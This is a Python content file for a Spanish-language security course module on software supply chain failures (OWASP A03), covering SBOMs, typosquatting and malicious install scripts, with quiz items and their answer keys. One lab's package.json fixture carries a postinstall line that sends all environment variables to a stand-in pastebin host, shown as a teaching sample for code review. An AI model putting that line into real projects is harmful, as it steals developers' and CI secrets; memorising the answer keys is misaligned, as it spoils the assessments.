from rutseg_content import Lab, Module, Activity, mc, act

# ═════════════════════════════════════════════════════════════════════════════
# A03 · Módulo 1 — Dependencias: lo que tu código no escribió
# (en cada mc(), el primer texto después de la explicación es la opción CORRECTA)
# ═════════════════════════════════════════════════════════════════════════════

SALIDA_NPM_VIEW = '''expresss@0.0.1 | ISC | deps: 1 | versions: 1
published 3 days ago by dev-tools-2025 <dev.tools.2025@proton.me>

scripts:
  postinstall: node setup.js

dist
.tarball: https://registry.npmjs.org/expresss/-/expresss-0.0.1.tgz

dependencies:
axios: ^1.6.0'''

QUE_ES = Lab(
    slug='que-es-una-falla-de-cadena-de-suministro',
    title='Qué es una falla de la cadena de suministro',
    ethics=True,
    content=r'''
## Objetivo

Al terminar sabrás qué es la cadena de suministro de software, por qué el OWASP Top 10:2025 la amplió a una categoría propia (A03) y cuáles son sus eslabones, con casos reales.

## El escenario

El backend del **Campus RutSeg** tiene 40 líneas en `package.json`… y más de 600 paquetes dentro de `node_modules`. El equipo escribió una parte pequeña de lo que realmente se ejecuta en producción.

## Qué es la cadena de suministro

Es **todo lo que participa en que tu software llegue a producción**, no solo tu código:

| Eslabón | Ejemplos |
|---|---|
| Dependencias | Librerías directas y las dependencias de esas dependencias (transitivas) |
| Registros | npm, PyPI, Maven, Docker Hub: de dónde se descargan |
| Construcción | El pipeline de CI/CD, sus *actions*, runners y secretos |
| Distribución | Los artefactos publicados, las imágenes, las actualizaciones automáticas |

Si cualquiera de esos eslabones se compromete, tu aplicación queda comprometida aunque tu código sea perfecto.

## Por qué A03 en 2025

Nació en 2013 como *"Uso de componentes con vulnerabilidades conocidas"*. En 2025 se amplió a **Fallas en la cadena de suministro de software**: ya no se trata solo de librerías desactualizadas, sino de **en quién confías y cómo lo verificas**. Fue la categoría más votada por la comunidad en la encuesta de OWASP.

## Casos que lo explican

- **SolarWinds (2020):** atacantes alteraron el **proceso de construcción** y una actualización firmada llevó una puerta trasera a miles de organizaciones.
- **Log4Shell (2021):** una vulnerabilidad en una librería de registros (Log4j) que estaba **en todas partes**, muchas veces como dependencia transitiva que nadie sabía que tenía.
- **xz utils (2024):** un colaborador se ganó la confianza del proyecto durante años y metió una puerta trasera en una herramienta de compresión usada por SSH en Linux.
- **Gusanos de npm (2025):** paquetes populares comprometidos robaban los tokens de los desarrolladores y se publicaban solos en otros paquetes.

## Cómo llega el ataque

1. **Vulnerabilidad conocida** en una dependencia que nadie actualizó (Log4Shell).
2. **Paquete malicioso**: un nombre parecido al real o un paquete legítimo secuestrado (lo verás en el lab 3).
3. **Pipeline comprometido**: el código está bien, pero se altera al construirlo (SolarWinds).

## 🧪 Pruébalo tú

1. Ubica cada incidente en el eslabón de la cadena que falló.
2. Revisa un paquete sospechoso antes de instalarlo.

## Idea clave

Tu aplicación es tu código **más todo en lo que confías para construirlo y ejecutarlo**. A03 pide saber qué es eso y verificarlo.
''',
    questions=[
        mc('¿Qué abarca la cadena de suministro de software?',
           'Abarca todo lo que participa en llevar el software a producción: dependencias, registros, el pipeline de construcción y la distribución.',
           'Todo lo que lleva el software a producción',
           'Solo las librerías que aparecen en package.json',
           'Solo los servidores donde corre la aplicación',
           'Solo el código que escribe el propio equipo',
           correct_at=0),
        mc('¿Qué es una dependencia transitiva?',
           'Es una dependencia de tus dependencias: no la instalaste tú directamente, pero se ejecuta en tu aplicación igual.',
           'Una dependencia que llega a través de otra librería',
           'Una dependencia que solo se usa en desarrollo',
           'Una dependencia que se descarga de un registro privado',
           'Una dependencia que ya no tiene mantenimiento',
           correct_at=2),
        mc('En el caso SolarWinds, ¿qué eslabón se comprometió?',
           'Los atacantes alteraron el proceso de construcción: la actualización salió firmada y con apariencia legítima, pero llevaba la puerta trasera.',
           'El proceso de construcción del software',
           'La contraseña de un usuario final',
           'Una consulta SQL de la aplicación web',
           'El certificado TLS del sitio público',
           correct_at=1),
        mc('¿Por qué Log4Shell afectó a tantas organizaciones que "no usaban" Log4j?',
           'Log4j venía como dependencia transitiva de muchos productos y frameworks; muchas organizaciones no sabían que lo tenían.',
           'Porque estaba dentro de otras librerías sin que lo supieran',
           'Porque se instalaba solo en todos los servidores Linux',
           'Porque los navegadores lo descargaban automáticamente',
           'Porque era parte del protocolo HTTP de los servidores',
           correct_at=3),
        mc('¿Qué cambió en 2025 respecto al antiguo "componentes con vulnerabilidades conocidas"?',
           'Se amplió de dependencias desactualizadas a todo el proceso: en quién confías (registros, mantenedores, pipeline) y cómo lo verificas.',
           'Se amplió a todo el proceso de construir y distribuir',
           'Se limitó solo a las librerías de JavaScript',
           'Se fusionó con la categoría de inyección SQL',
           'Se eliminó del Top 10 por ser poco frecuente',
           correct_at=0),
        act('Ubica cada incidente en el eslabón de la cadena que falló.',
            'Cada caso compromete un eslabón distinto: una librería vulnerable, un paquete falso o secuestrado, el pipeline de construcción o la distribución de actualizaciones.',
            Activity(
                type='classify',
                title='¿Qué eslabón falló?',
                instructions='Lee cada incidente y ubícalo en el eslabón de la cadena de suministro que se comprometió.',
                success='Bien. Cada eslabón necesita su propia defensa: inventario y parches, verificación de paquetes, pipeline protegido y firmas en la distribución.',
                hint='Pregúntate dónde entró el problema: ¿en una librería que ya existía, en un paquete nuevo o falso, en la construcción o al entregar la actualización?',
                config={
                    'buckets': [
                        {'id': 'vuln', 'label': 'Dependencia con vulnerabilidad conocida'},
                        {'id': 'malicioso', 'label': 'Paquete malicioso o secuestrado'},
                        {'id': 'build', 'label': 'Pipeline de construcción'},
                    ],
                    'items': [
                        {'id': 'a', 'text': 'Un servidor usa Log4j 2.14 meses después de publicado el parche de Log4Shell.'},
                        {'id': 'b', 'text': 'Alguien publica "expresss" en npm, con una s de más, y roba variables de entorno al instalarse.'},
                        {'id': 'c', 'text': 'Un atacante modifica el script de compilación y el binario oficial sale con una puerta trasera.'},
                        {'id': 'd', 'text': 'Roban el token npm de un mantenedor y publican una versión nueva de su paquete con malware.'},
                        {'id': 'e', 'text': 'Una action de GitHub sin fijar a un commit cambia y empieza a enviar los secretos del CI a otro servidor.'},
                        {'id': 'f', 'text': 'La app usa una versión de una librería de imágenes con un fallo de ejecución remota ya publicado.'},
                    ],
                },
                solution={'answers': {'a': 'vuln', 'b': 'malicioso', 'c': 'build', 'd': 'malicioso', 'e': 'build', 'f': 'vuln'}},
            )),
        act('Antes de instalarlo, revisa la información del paquete "expresss" que alguien sugirió en el foro.',
            'npm view muestra la información pública del paquete sin instalarlo: una sola versión de hace 3 días, un autor desconocido y un script postinstall. Todo indica un typosquatting de express.',
            Activity(
                type='terminal',
                title='Un nombre casi idéntico',
                instructions=(
                    '## Escenario\n\n'
                    'En el foro del Campus alguien recomienda instalar `expresss` "porque es más rápido que express". '
                    'Antes de instalar algo, se revisa.\n\n'
                    '## Tu tarea\n\n'
                    'Usa `npm view` para ver la información pública del paquete `expresss` **sin instalarlo**.'
                ),
                expected='npm view expresss',
                accepted=['npm info expresss', 'npm show expresss', 'npm view expresss --json', 'npm v expresss'],
                hint='La forma es: npm view <nombre-del-paquete>',
                config={'output': SALIDA_NPM_VIEW},
                success='Una versión publicada hace 3 días, un autor anónimo y un postinstall que ejecuta setup.js al instalar. El paquete real es express (con una s): esto es typosquatting.',
            )),
    ],
)

SBOM_CAMPUS = [
    ['express', '4.21.1', 'directa', 'MIT', '—'],
    ['jsonwebtoken', '9.0.2', 'directa', 'MIT', '—'],
    ['pg', '8.11.3', 'directa', 'MIT', '—'],
    ['log4js', '6.9.1', 'directa', 'Apache-2.0', '—'],
    ['semver', '7.5.1', 'transitiva (nodemon)', 'ISC', 'CVE-2022-25883 · CVSS 7.5 · EPSS 0,4 %'],
    ['ip', '1.1.8', 'transitiva (socks)', 'MIT', 'CVE-2023-42282 · CVSS 9.8 · EPSS 0,2 %'],
    ['xml2js', '0.4.23', 'transitiva (aws-sdk)', 'MIT', 'CVE-2023-0842 · CVSS 5.3 · EPSS 0,1 %'],
    ['tar', '6.1.11', 'transitiva (node-gyp)', 'ISC', 'CVE-2024-28863 · CVSS 6.5 · EPSS 0,1 %'],
    ['follow-redirects', '1.15.4', 'transitiva (axios)', 'MIT', 'CVE-2024-28849 · CVSS 6.5 · EPSS 0,1 %'],
]

SALIDA_SYFT = '''✔ Indexed file system                    .
✔ Cataloged contents                     612 packages
[0000]  INFO  wrote cyclonedx-json to sbom.json

$ jq '.components | length' sbom.json
612'''

SBOM = Lab(
    slug='auditoria-de-dependencias-y-sbom',
    title='Inventario de dependencias: SBOM y vulnerabilidades conocidas',
    content=r'''
## Objetivo

Al terminar sabrás qué es un SBOM, cómo se genera, cómo se leen los identificadores de una vulnerabilidad (CVE, CVSS, EPSS) y cómo decidir qué actualizar primero.

## El escenario

Sale una alerta: *"vulnerabilidad crítica en la librería X"*. La pregunta del día es **"¿la usamos?"**. Sin inventario, responderla toma días de búsqueda. Con inventario, es una consulta.

## SBOM: la lista de ingredientes

Un **SBOM** (*Software Bill of Materials*) es el inventario de **todos** los componentes de una aplicación: nombre, versión exacta, origen, licencia y si es directa o transitiva. Los formatos estándar son **CycloneDX** y **SPDX**.

```bash
syft . -o cyclonedx-json > sbom.json
```

`syft` recorre el proyecto (o una imagen de contenedor) y escribe el SBOM. Con él, *"¿usamos Log4j 2.14?"* se responde en segundos y se puede guardar con cada versión que se despliega.

## Lockfiles: versiones exactas

`package.json` dice `"express": "^4.21.0"` (cualquier 4.x mayor o igual). El **lockfile** (`package-lock.json`, `poetry.lock`) fija la versión exacta de cada paquete, transitivas incluidas. Sin lockfile, dos instalaciones del mismo proyecto pueden traer versiones distintas.

- Se sube al repositorio.
- En el CI se instala con `npm ci`, que respeta el lockfile al pie de la letra.

## Leer una vulnerabilidad

| Dato | Qué dice |
|---|---|
| **CVE** | El identificador único: `CVE-2021-44228` es Log4Shell |
| **CVSS** | Qué tan grave sería (0 a 10) |
| **EPSS** | Probabilidad de que se explote en los próximos 30 días |
| **KEV** (CISA) | Lista de vulnerabilidades que **ya se están explotando** |

Con cientos de alertas, no todo es urgente. Un orden razonable: primero lo que está en **KEV**, luego lo de **CVSS alto y EPSS alto**, y siempre preguntando **¿el código vulnerable se usa de verdad en nuestra app?**

## Herramientas de análisis (SCA)

`npm audit`, `pip-audit`, Dependabot, Renovate, OSV-Scanner, Trivy o Grype cruzan tu inventario con las bases de vulnerabilidades. Lo importante es que corran **solas** en el CI y en cada *pull request*, no una vez al año.

## 🧪 Pruébalo tú

1. Genera el SBOM del backend del Campus.
2. Revisa el SBOM y decide qué componente actualizar primero.

## Idea clave

No puedes proteger lo que no sabes que tienes. SBOM + lockfile + análisis automático convierten *"¿lo usamos?"* en una consulta.
''',
    questions=[
        mc('¿Qué es un SBOM?',
           'Es el inventario de todos los componentes de una aplicación, con versión exacta, origen y licencia, incluidas las dependencias transitivas.',
           'El inventario de todos los componentes del software',
           'Un escáner que bloquea paquetes maliciosos',
           'La firma digital de una versión publicada',
           'Un registro privado de paquetes de la empresa',
           correct_at=0),
        mc('¿Para qué sirve el lockfile (package-lock.json)?',
           'Fija la versión exacta de cada paquete, transitivas incluidas, para que todas las instalaciones traigan lo mismo.',
           'Para fijar la versión exacta de cada paquete instalado',
           'Para cifrar las dependencias dentro del repositorio',
           'Para impedir que se agreguen dependencias nuevas',
           'Para guardar las credenciales del registro de npm',
           correct_at=2),
        mc('Una vulnerabilidad tiene CVSS 9.8 y EPSS 0,2 %; otra, CVSS 7.5 y está en el catálogo KEV. ¿Cuál va primero?',
           'KEV lista vulnerabilidades que ya se están explotando. Esa urgencia pesa más que un CVSS alto con muy baja probabilidad de explotación.',
           'La de KEV, porque ya se está explotando',
           'La de CVSS 9.8, porque su puntaje es mayor',
           'Ninguna, porque las dos tienen parche',
           'Las dos al tiempo, en orden alfabético',
           correct_at=1),
        mc('¿Qué diferencia hay entre npm install y npm ci en el pipeline?',
           'npm ci instala exactamente lo del lockfile y falla si no coincide con package.json; npm install puede actualizar versiones dentro de los rangos.',
           'npm ci respeta el lockfile; npm install puede cambiar versiones',
           'npm ci instala más rápido porque omite las transitivas',
           'npm ci revisa las vulnerabilidades y npm install no',
           'No hay diferencia: son dos nombres del mismo comando',
           correct_at=3),
        mc('¿Cuándo deberían correr las herramientas de análisis de dependencias?',
           'Deben correr solas y siempre: en cada pull request y de forma periódica, porque cada día se publican vulnerabilidades nuevas en paquetes viejos.',
           'Automáticamente en cada pull request y de forma periódica',
           'Solo antes del lanzamiento de cada versión mayor',
           'Una vez al año, durante la auditoría externa',
           'Solo cuando un usuario reporta un problema',
           correct_at=0),
        act('Genera el SBOM del backend del Campus en formato CycloneDX.',
            'syft recorre el proyecto y escribe un inventario estándar. Guardado con cada versión, responde "¿usamos X?" en segundos.',
            Activity(
                type='terminal',
                title='La lista de ingredientes',
                instructions=(
                    '## Escenario\n\n'
                    'Estás en la carpeta del backend del Campus. Tienes instalado `syft`.\n\n'
                    '## Tu tarea\n\n'
                    'Genera el SBOM del directorio actual (`.`) en formato **CycloneDX JSON** (`-o cyclonedx-json`) y guárdalo en `sbom.json`.'
                ),
                expected='syft . -o cyclonedx-json > sbom.json',
                accepted=['syft dir:. -o cyclonedx-json > sbom.json', 'syft . -o cyclonedx-json=sbom.json',
                          'syft . --output cyclonedx-json > sbom.json', 'syft scan . -o cyclonedx-json > sbom.json',
                          'syft . -o cyclonedx-json --file sbom.json'],
                hint='La forma es: syft . -o <formato> > sbom.json',
                config={'output': SALIDA_SYFT},
                success='612 componentes inventariados, cuando package.json solo nombra 14. Ese SBOM es lo que se cruza con las bases de vulnerabilidades.',
            )),
        act('Revisa el SBOM con vulnerabilidades y escribe qué componente actualizarías primero.',
            'ip 1.1.8 tiene CVSS 9.8, el más alto del inventario, y llega como transitiva de socks. Las demás son de gravedad media. Se actualiza subiendo socks o forzando la versión corregida de ip.',
            Activity(
                type='log',
                title='¿Qué se actualiza primero?',
                instructions=(
                    'Este es el SBOM del Campus cruzado con la base de vulnerabilidades. Ninguna aparece en el catálogo KEV.\n\n'
                    'Ordena por la columna de vulnerabilidad y escribe el **nombre del componente** que atenderías primero.'
                ),
                success='Correcto: ip, con CVSS 9.8. Como es transitiva (llega por socks), la corrección es actualizar socks o fijar la versión corregida de ip.',
                hint='Sin nada en KEV, el criterio que queda es la gravedad (CVSS). Busca el número más alto.',
                config={
                    'columns': ['Componente', 'Versión', 'Tipo', 'Licencia', 'Vulnerabilidad'],
                    'rows': SBOM_CAMPUS,
                    'answerLabel': 'Componente que va primero',
                },
                solution={'answer': 'ip', 'accept': ['ip 1.1.8', 'ip@1.1.8'], 'mode': 'ci'},
            )),
    ],
)

PACKAGE_JSON = '''{
  "name": "campus-backend",
  "version": "2.4.0",
  "scripts": {
    "start": "node src/index.js",
    "postinstall": "node -e \\"require('https').get('https://pastebin.example/r/'+Buffer.from(JSON.stringify(process.env)).toString('base64'))\\""
  },
  "dependencies": {
    "express": "^4.21.1",
    "pg": "^8.11.3",
    "jsonwebtoken": "^9.0.2"
  }
}'''

MALICIOSOS = Lab(
    slug='paquetes-maliciosos-y-typosquatting',
    title='Paquetes maliciosos: typosquatting, confusión de dependencias y scripts de instalación',
    ethics=True,
    content=r'''
## Objetivo

Al terminar reconocerás las formas en que un paquete malicioso llega a un proyecto (nombres parecidos, confusión de dependencias, cuentas secuestradas) y cómo se ejecuta sin que nadie lo llame: los scripts de instalación.

## El escenario

Un PR al backend del Campus agrega "solo una dependencia". Después de que el CI lo instaló, alguien notó tráfico saliente raro desde el runner.

## Cómo llega un paquete malicioso

| Técnica | Cómo funciona |
|---|---|
| **Typosquatting** | Un nombre casi igual al real: `expresss`, `reqeusts`, `lodahs`. Basta un error al escribir. |
| **Confusión de dependencias** | La empresa usa un paquete interno `campus-utils`. Alguien publica `campus-utils` en el registro público con una versión más alta, y el instalador prefiere esa. |
| **Cuenta secuestrada** | Roban el token o la cuenta de un mantenedor real y publican una versión con malware de un paquete legítimo y popular. |
| **Proyecto abandonado** | Alguien "adopta" un paquete sin mantenimiento y le agrega código malicioso en una versión nueva. |

## El momento del ataque: la instalación

En npm, un paquete puede definir scripts que se ejecutan **al instalarlo**: `preinstall`, `install`, `postinstall`. Con solo hacer `npm install`, ese código corre en tu máquina o en el runner del CI, con acceso a:

- variables de entorno (tokens, claves de la nube, credenciales de la base de datos),
- archivos como `~/.npmrc` o `~/.ssh`,
- la red.

Así funcionaron los **gusanos de npm de 2025**: robaban el token del desarrollador al instalarse y con él publicaban versiones infectadas de sus otros paquetes.

## Defensas

- Revisar **antes** de agregar: nombre exacto, autor, antigüedad, descargas, repositorio real (`npm view`).
- En el CI: `npm ci --ignore-scripts` cuando el proyecto no los necesita, y runners **sin secretos** en la etapa de instalación.
- Para paquetes internos: un **scope** propio (`@campus/utils`) y que el registro privado sea el único para ese scope.
- Lockfile en el repositorio y revisión de los cambios del lockfile en cada PR.
- Tokens de publicación con MFA y vida corta.

## 🧪 Pruébalo tú

1. Clasifica cada nombre: ¿paquete real o sospechoso?
2. Revisa el `package.json` del PR y encuentra la línea que roba los secretos.

## Idea clave

Instalar un paquete es **ejecutar código de un desconocido**. Se revisa antes de agregarlo y se instala donde no haya secretos que robar.
''',
    questions=[
        mc('¿Qué es el typosquatting en un registro de paquetes?',
           'Es publicar un paquete con un nombre casi igual al de uno popular, esperando que alguien se equivoque al escribirlo.',
           'Publicar un paquete con un nombre casi igual al real',
           'Robar la cuenta del mantenedor de un paquete popular',
           'Llenar el registro de paquetes vacíos sin código',
           'Cambiar la licencia de un paquete sin avisar',
           correct_at=0),
        mc('¿En qué consiste la confusión de dependencias?',
           'Alguien publica en el registro público un paquete con el nombre de uno interno y una versión mayor; el instalador puede preferir el público.',
           'Un paquete público suplanta a uno interno con el mismo nombre',
           'Dos paquetes internos usan el mismo número de versión',
           'El lockfile y package.json piden versiones distintas',
           'Un paquete depende de otro que ya no existe',
           correct_at=3),
        mc('¿Por qué los scripts postinstall son tan peligrosos?',
           'Se ejecutan automáticamente al instalar, con acceso a las variables de entorno, archivos y red de la máquina o del runner.',
           'Porque se ejecutan solos al instalar, con acceso a los secretos',
           'Porque solo se pueden revisar después de desplegar',
           'Porque borran el lockfile del proyecto al terminar',
           'Porque desactivan el análisis de vulnerabilidades',
           correct_at=1),
        mc('El Campus tiene un paquete interno llamado campus-utils. ¿Qué evita la confusión de dependencias?',
           'Un scope propio (@campus/utils) asociado al registro privado hace que el instalador nunca busque ese nombre en el registro público.',
           'Usar un scope propio ligado solo al registro privado',
           'Ponerle una versión muy alta al paquete interno',
           'Escribir el nombre del paquete en mayúsculas',
           'Instalar el paquete interno con npm install -g',
           correct_at=2),
        mc('¿Qué hacían los gusanos de npm de 2025 al instalarse?',
           'Robaban el token npm del desarrollador y lo usaban para publicar versiones infectadas de sus otros paquetes, propagándose solos.',
           'Robaban tokens npm y se publicaban en otros paquetes',
           'Cifraban los archivos del proyecto y pedían rescate',
           'Borraban el repositorio remoto en GitHub',
           'Minaban criptomonedas en el navegador del usuario',
           correct_at=0),
        act('Clasifica cada paquete que aparece en el PR: ¿es el real o es sospechoso?',
            'Los reales tienen el nombre exacto y un historial largo. Los sospechosos imitan nombres populares, tienen pocas descargas y son recientes, o suplantan un paquete interno.',
            Activity(
                type='classify',
                title='¿Real o sospechoso?',
                instructions='Estos son paquetes que distintos PR quieren agregar al Campus. Clasifícalos con los datos que se ven.',
                success='Bien revisado. Nombre exacto, antigüedad, descargas y el scope correcto son las primeras señales.',
                hint='Desconfía de los nombres con letras de más o cambiadas, de lo publicado hace días y de lo que tenga el nombre de un paquete interno sin el scope.',
                config={
                    'buckets': [{'id': 'real', 'label': 'Paquete real'}, {'id': 'sospechoso', 'label': 'Sospechoso'}],
                    'items': [
                        {'id': 'a', 'text': 'express — 32 millones de descargas por semana, publicado en 2010'},
                        {'id': 'b', 'text': 'expresss — 40 descargas, una sola versión de hace 3 días'},
                        {'id': 'c', 'text': 'campus-utils 99.0.0 en el registro público (el interno es @campus/utils 1.4.0)'},
                        {'id': 'd', 'text': '@campus/utils 1.4.0 desde el registro privado del Campus'},
                        {'id': 'e', 'text': 'jsonwebtokn — 120 descargas, con un script postinstall'},
                        {'id': 'f', 'text': 'jsonwebtoken — 18 millones de descargas por semana, repositorio de Auth0'},
                    ],
                },
                solution={'answers': {'a': 'real', 'b': 'sospechoso', 'c': 'sospechoso', 'd': 'real', 'e': 'sospechoso', 'f': 'real'}},
            )),
        act('Revisa el package.json del PR y encuentra la línea que roba los secretos del runner.',
            'La línea 6 define un postinstall que convierte todas las variables de entorno en Base64 y las envía a un servidor externo apenas alguien instala.',
            Activity(
                type='code_review',
                title='Una dependencia y algo más',
                instructions='Este es el `package.json` que llegó en el PR. **Haz clic en la línea** que se ejecuta sola al instalar y envía datos afuera, y elige qué hacer.',
                success='Exacto: el postinstall manda process.env completo (tokens, DATABASE_URL, claves) a un pastebin. Se rechaza el PR, se rotan los secretos del runner y se instala con --ignore-scripts.',
                hint='Busca dentro de "scripts" algo que se ejecute al instalar y que use https y process.env.',
                config={'language': 'json', 'code': PACKAGE_JSON, 'fixes': [
                    {'id': 'reject', 'text': 'Rechazar el PR, rotar los secretos del runner e instalar en el CI con npm ci --ignore-scripts'},
                    {'id': 'pin', 'text': 'Fijar la versión exacta de express para que no cambie'},
                    {'id': 'audit', 'text': 'Correr npm audit y aceptar el PR si no hay vulnerabilidades'},
                    {'id': 'https', 'text': 'Cambiar https por http para poder inspeccionar el tráfico'},
                ]},
                solution={'line': 6, 'fix': 'reject',
                          'lineFeedback': 'Esa es la línea. Pero ese arreglo deja el robo funcionando. Busca el que lo detiene y limpia lo que ya se filtró.'},
            )),
    ],
)

MODULO_1 = Module(
    slug='gestion-de-dependencias',
    title='Dependencias: lo que tu código no escribió',
    description='Qué es la cadena de suministro, cómo se inventaría con un SBOM y se prioriza lo vulnerable, y cómo llegan los paquetes maliciosos.',
    labs=[QUE_ES, SBOM, MALICIOSOS],
)
